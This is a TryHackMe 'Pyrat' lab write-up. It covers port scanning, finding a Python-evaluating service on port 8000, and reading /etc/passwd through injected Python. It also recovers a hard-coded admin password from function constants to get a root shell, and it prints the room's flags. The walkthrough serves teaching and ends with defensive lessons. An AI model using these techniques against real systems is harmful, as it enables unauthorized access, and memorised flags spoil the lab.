# Pyrat — TryHackMe Write-up

> A practical walkthrough focused on enumeration, identifying an unusual Python-based service, inspecting its runtime, and obtaining an administrative shell.

**Platform:** TryHackMe  
**Room:** Pyrat  
**Target used during this session:** `10.129.131.211`  
**Attacker environment:** Ubuntu Linux  
**Scope:** The assigned TryHackMe target only

---

## Table of Contents

1. [Overview](#overview)
2. [Initial Connectivity Check](#1-initial-connectivity-check)
3. [Port Scanning](#2-port-scanning)
4. [Service Enumeration](#3-service-enumeration)
5. [Investigating Port 8000](#4-investigating-port-8000)
6. [Enumerating the Python Runtime](#5-enumerating-the-python-runtime)
7. [Inspecting the Application's Functions](#6-inspecting-the-applications-functions)
8. [Authenticating to the Admin Interface](#7-authenticating-to-the-admin-interface)
9. [Obtaining the Shell and Reading the Flags](#8-obtaining-the-shell-and-reading-the-flags)
10. [What Made the Difference](#what-made-the-difference)
11. [Security Lessons](#security-lessons)
12. [Screenshots to Include](#screenshots-to-include)

---

## Overview

The first scan exposed two TCP ports: SSH on port `22` and an unfamiliar service on port `8000`. The HTTP response from port `8000` looked unusual, and connecting to it directly with Netcat revealed that it was evaluating Python input rather than behaving like a conventional website or shell.

The Python runtime provided a useful way to inspect the application's global names and the constants stored in one of its functions. That inspection revealed the application's administrative password. A new connection was then used to authenticate to the admin interface and request a shell. The shell identified itself as `root`, allowing access to both flag files.

The important part of this machine was not running a large collection of scanners. It was recognising what the service was doing, then carefully inspecting the functionality it exposed.

## 1. Initial Connectivity Check

I started by checking whether the target responded to ICMP:

```bash
ping 10.129.131.211
```

The first attempt received no replies, but subsequent attempts succeeded. This showed that connectivity was intermittent at first, rather than proving that the target was offline. I stopped the ping with `Ctrl+C` once I had enough information and moved on to TCP scanning.

**Why run this check?** A ping is a quick way to get an initial indication that a host is reachable. It is not conclusive: hosts and networks can filter or rate-limit ICMP while still allowing TCP connections.

## 2. Port Scanning

I first scanned the full TCP port range and saved the results to a file:

```bash
sudo nmap -p- -sS -T4 --min-rate 1000 --open -oN all-ports.txt 10.129.131.211
```

The scan reported the host as up and found two open TCP ports:

| Port | State | Service reported by Nmap |
|---|---|---|
| `22/tcp` | open | `ssh` |
| `8000/tcp` | open | `http-alt` |

The other ports were reported as closed or filtered.

**What the options mean:**

- `-p-` scans TCP ports 1 through 65535 instead of only Nmap's default set.
- `-sS` performs a TCP SYN scan.
- `-T4` uses a faster timing profile.
- `--min-rate 1000` asks Nmap to maintain a minimum packet rate where network conditions allow it.
- `--open` limits the displayed results to ports that Nmap identifies as open.
- `-oN all-ports.txt` saves the output in normal Nmap format so it can be reviewed later.

The two open ports gave me a clear next step: identify the SSH version and investigate what was actually listening on port `8000`.

## 3. Service Enumeration

I used Nmap's default scripts and version detection against the two open ports:

```bash
sudo nmap -sC -sV -p22,8000 -oN service-scan.txt 10.129.131.211
```

The relevant results were:

```text
22/tcp   open  ssh      OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
8000/tcp open  http-alt SimpleHTTP/0.6 Python/3.11.2
```

Port `22` was running OpenSSH. Port `8000` was identified as Python's `SimpleHTTP/0.6`, but the service fingerprint contained unusual responses such as Python errors when Nmap sent HTTP-like requests.

**Why this scan?** The first scan tells us which ports are open. Version detection and the default scripts provide more detail about the software behind those ports. The output for port `8000` did not look like a normal web application, so I decided to test it manually.

## 4. Investigating Port 8000

### 4.1 Send a normal HTTP request

I started with `curl`:

```bash
curl -i --max-time 5 http://10.129.131.211:8000/
```

The server returned HTTP `200 OK`, identified itself as `SimpleHTTP/0.6 Python/3.11.2`, and displayed:

```text
Try a more basic connection
```

This response suggested that a normal browser-style HTTP request was not the intended way to interact with the service.

### 4.2 Connect directly with Netcat

I then opened a raw TCP connection:

```bash
nc -nv 10.129.131.211 8000
```

I tried entering a familiar Linux command:

```text
ls
```

Instead of listing files, the service replied:

```text
name 'ls' is not defined
```

That error was the turning point. `ls` is a shell command, but the response looked like a Python `NameError`. The service was treating the submitted line as Python input, not passing it to a normal Linux shell.

I tested a simple Python expression and a print statement:

```python
1 + 1
```

```python
print("Hello Pyrat")
```

The `print()` statement returned `Hello Pyrat`. Expressions without `print()` did not visibly return their values in this interaction, so I used `print()` for the remaining checks.

**Why this mattered:** Recognising the input language prevented me from wasting time trying to use Bash commands in a Python interpreter. From this point onward, I used Python expressions to inspect the process and its environment.

## 5. Enumerating the Python Runtime

The service accepted Python expressions, including access to imported modules. I used Python's `os` module to inspect the process context.

### 5.1 Check the working directory

```python
print(__import__("os").getcwd())
```

The service returned:

```text
/root
```

This was interesting, but a working directory does **not** tell us which user the process is running as. A process can have `/root` as its current directory without having root privileges.

### 5.2 Identify the process user and group

```python
print(__import__("os").getuid())
```

```python
print(__import__("os").getgid())
```

Both returned `33`. I then checked the effective UID and supplementary groups:

```python
print(__import__("os").geteuid())
```

```python
print(__import__("os").getgroups())
```

The effective UID was also `33`, and the supplementary group list was empty. On Ubuntu, UID `33` is commonly assigned to `www-data`. The account listing later confirmed that mapping.

### 5.3 Inspect the filesystem layout

To list the root directory:

```python
print(__import__("os").listdir("/"))
```

To list the home directories:

```python
print(__import__("os").listdir("/home"))
```

The `/home` listing contained:

```text
['ubuntu', 'think']
```

I could list `/home/ubuntu`, but attempting to list `/home/think` returned a permission error:

```python
print(__import__("os").listdir("/home/think"))
```

```text
[Errno 13] Permission denied: '/home/think'
```

This confirmed that the Python process was not operating with unrestricted filesystem access.

I also checked a couple of common application locations:

```python
print(__import__("os").listdir("/var/www"))
```

That path did not exist on this target. The `/opt` directory contained an entry named `dev`:

```python
print(__import__("os").listdir("/opt"))
```

The output was:

```text
['dev']
```

### 5.4 Read the local account list

The account database can help identify valid local usernames and their home directories. I read `/etc/passwd` through the Python interpreter:

```python
print(open("/etc/passwd").read())
```

The relevant entries were:

```text
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
think:x:1000:1000:,,,:/home/think:/bin/bash
ubuntu:x:1001:1002:Ubuntu:/home/ubuntu:/bin/bash
```

This tied UID `33` to `www-data` and identified `think` as a regular user with a home directory at `/home/think`.

**Why this enumeration mattered:** I had established that the service was executing Python as `www-data`, not root. I also identified a likely user account, but its home directory was protected. I needed to understand the application itself rather than assume that the `/root` working directory granted root access.

## 6. Inspecting the Application's Functions

The service was exposing a Python execution context with application objects already loaded. Python's `globals()` function returns the names currently defined in that global namespace.

I listed the global names, omitting names that begin with double underscores:

```python
print(sorted([x for x in globals() if not x.startswith("__")]))
```

Among the returned names were:

```text
admins
change_uid
exec_python
get_admin
handle_client
shell
start_server
```

These names were more informative than the earlier filesystem listing. In particular, `get_admin` suggested that the application had an administrative authentication function, while `shell` suggested that an authenticated user could request a shell.

### Inspect the constants in `get_admin`

Python function objects expose a code object through the `__code__` attribute. Its `co_consts` field contains constants used by the function. I inspected those constants:

```python
print(get_admin.__code__.co_consts)
```

The returned tuple included the following strings:

```text
'Start a fresh client to begin.'
'abc123'
'Password:'
'Welcome Admin!!! Type "shell" to begin'
```

This revealed the password used by the application's admin flow: `abc123`.

**Why this worked:** The application had made its Python objects available inside the interpreter. Inspecting a function's code constants exposed a literal string used by that function. This is an application information-disclosure issue: secrets embedded directly in application code can be recovered by anyone who can inspect that code or its runtime objects.

## 7. Authenticating to the Admin Interface

The function's constants also included the instruction `Start a fresh client to begin.` I therefore closed the existing Netcat connection with `Ctrl+C` and opened a new one:

```bash
nc -nv 10.129.131.211 8000
```

The first line sent to the fresh connection was:

```text
admin
```

The service replied with:

```text
Password:
```

I entered the password discovered in the previous step:

```text
abc123
```

The service confirmed authentication:

```text
Welcome Admin!!! Type "shell" to begin
```

The password was for the application's admin interface on TCP port `8000`. It was **not** an SSH password, which is why attempting to use it with `ssh admin@10.129.131.211` did not work.

## 8. Obtaining the Shell and Reading the Flags

After successful authentication, the service explicitly instructed me to type `shell`. I sent:

```text
shell
```

The service opened a shell. I verified the effective account rather than assuming that an administrative application login automatically meant operating-system root access:

```bash
whoami
```

The result was:

```text
root
```

I also checked the account details:

```bash
id
```

The shell was running with root privileges. This confirmed that the admin authentication path provided a root shell on the target.

### User flag

The user account identified earlier was `think`, so I moved to its home directory and read the user flag:

```bash
cat /home/think/user.txt
```

<details>
<summary>Reveal the user flag</summary>

```text
996bdb1f619a68361417cabca5454705
```

</details>

### Root flag

Since `whoami` confirmed root, I read the root flag:

```bash
cat /root/root.txt
```

<details>
<summary>Reveal the root flag</summary>

```text
ba5ed03e9e74bb98054438480165e221
```

</details>

At this point, both flag files had been read and the machine was completed.

---

## What Made the Difference

The key observations that moved the investigation forward were:

1. **Port 8000 did not behave like a normal website.** The HTTP response suggested using a more basic connection, and raw TCP input produced Python errors.
2. **The service was evaluating Python input.** A Python `NameError` for `ls` and successful `print()` calls identified the input language.
3. **The process identity was not the same as its working directory.** `getcwd()` returned `/root`, but `getuid()` and `geteuid()` returned `33`, which mapped to `www-data`.
4. **The running application's namespace exposed useful functions.** `globals()` revealed `get_admin` and `shell`.
5. **Function introspection exposed a hard-coded admin password.** `get_admin.__code__.co_consts` contained `abc123` and the admin prompt text.
6. **A fresh connection was required for the admin flow.** Sending `admin`, then the recovered password, and then `shell` produced a shell that verified as root.

## Security Lessons

This room demonstrates several mistakes that can turn an unusual service into a serious security issue:

- **Do not expose a Python evaluator to untrusted clients.** Evaluating client-controlled Python input can expose application objects and provide access to the process's capabilities. A narrow, explicitly designed protocol is safer than a general-purpose interpreter.
- **Do not store passwords in source code.** Hard-coded secrets can be recovered through source review, debugging, memory inspection, or runtime introspection. Use a secret manager or protected configuration and rotate credentials when exposure is suspected.
- **Do not let an application-level admin feature grant an unrestricted root shell.** The service should run with the least privileges required. Administrative authentication should not automatically become operating-system superuser access.
- **Treat process identity and filesystem location as separate facts.** A process working in `/root` is not necessarily running as root. Verify its UID, effective UID, groups, and actual permissions.
- **Keep debugging and introspection interfaces private.** Exposing globals, function objects, stack information, or other runtime internals can reveal implementation details and secrets.

## Screenshots to Include

For a polished GitHub README, capture your own terminal screenshots and place them in a `screenshots/` folder in the repository. These are the most useful points to document:

| Suggested filename | What to capture | Where it belongs |
|---|---|---|
| `01-port-scan.png` | Nmap full TCP scan showing ports 22 and 8000 | Port Scanning |
| `02-service-scan.png` | Nmap service/version detection | Service Enumeration |
| `03-python-service.png` | `curl` response and Netcat `NameError` / Python test | Investigating Port 8000 |
| `04-runtime-enumeration.png` | UID/GID, working directory, and `/home` listing | Enumerating the Python Runtime |
| `05-function-inspection.png` | Global names and `get_admin` constants | Inspecting the Application's Functions |
| `06-admin-authentication.png` | Fresh Netcat connection, admin prompt, and successful authentication | Authenticating to the Admin Interface |
| `07-root-shell.png` | `whoami` and `id` showing root | Obtaining the Shell |
| `08-flags.png` | Flag files, with values obscured if the repository is public | Reading the Flags |

Avoid including unrelated desktop content, personal information, terminal history, SSH private keys, or credentials for accounts outside the lab. The admin password in this walkthrough belongs to the training target; keep it inside the spoiler or omit it if you prefer a no-spoiler publication.

---

## Final Notes

This walkthrough records the path observed during my session against the assigned TryHackMe target. The target IP may change when the room is restarted, so replace `10.129.131.211` with the address shown in your own room instance.

**Result:** User flag obtained and root access confirmed.
